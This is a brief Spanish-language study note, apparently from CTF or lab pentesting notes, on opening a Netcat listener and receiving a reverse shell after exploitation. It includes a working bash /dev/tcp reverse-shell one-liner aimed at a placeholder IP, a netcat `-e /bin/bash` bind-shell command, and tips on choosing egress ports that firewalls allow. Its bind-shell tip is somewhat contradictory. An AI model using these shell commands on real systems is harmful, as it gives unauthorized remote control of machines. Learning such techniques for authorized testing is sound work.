# Listener con Netcat (nc)

## Qué es
`nc` (Netcat) es la "navaja suiza" de red. En modo listen (`-l`) abre un socket
que escucha conexiones entrantes en un puerto: se usa para **recibir reverse
shells** tras explotar un servicio, o montar un bind shell.

## Comando base (listener)
    nc -nlvp 443

- `-n` — no resuelve DNS (usa IPs tal cual, más rápido).
- `-l` — listen mode: queda a la espera de conexiones entrantes.
- `-v` — verbose: avisa cuando llega una conexión (IP/puerto del que conecta).
- `-p 443` — puerto a escuchar (443 en el ejemplo; usa uno que el firewall del
  objetivo deje salir: 443/80/53 suelen funcionar en redes restringidas).

## Uso típico (reverse shell)
1. En tu máquina (atacante) levantas el listener:
       nc -nlvp 443
2. En el objetivo (ya con ejecución de comandos) disparas la conexión de vuelta:
       bash -c 'bash -i >& /dev/tcp/TU_IP/443 0>&1'
3. La shell aparece en tu terminal `nc`.

## Notas (apuntes)
- El puerto debe estar libre en tu máquina y alcanzable desde el objetivo.
- La versión OpenBSD de `nc` no soporta `-e`; para bind shell usa
  `mkfifo` + `nc -l -p 443 -e /bin/bash`, o directamente `ncat` (de Nmap).
- Alternativas de listener: `ncat`, `socat`, `pwncat`, o `msfconsole`
  (multi/handler, más robusto para shells).
- Solo en entornos autorizados (CTF / lab propio).

## Cuándo usarlo
Fase de post-explotación: cuando ya lograste ejecución remota (RCE) y quieres una
shell interactiva estable en vez de correr comandos sueltos.
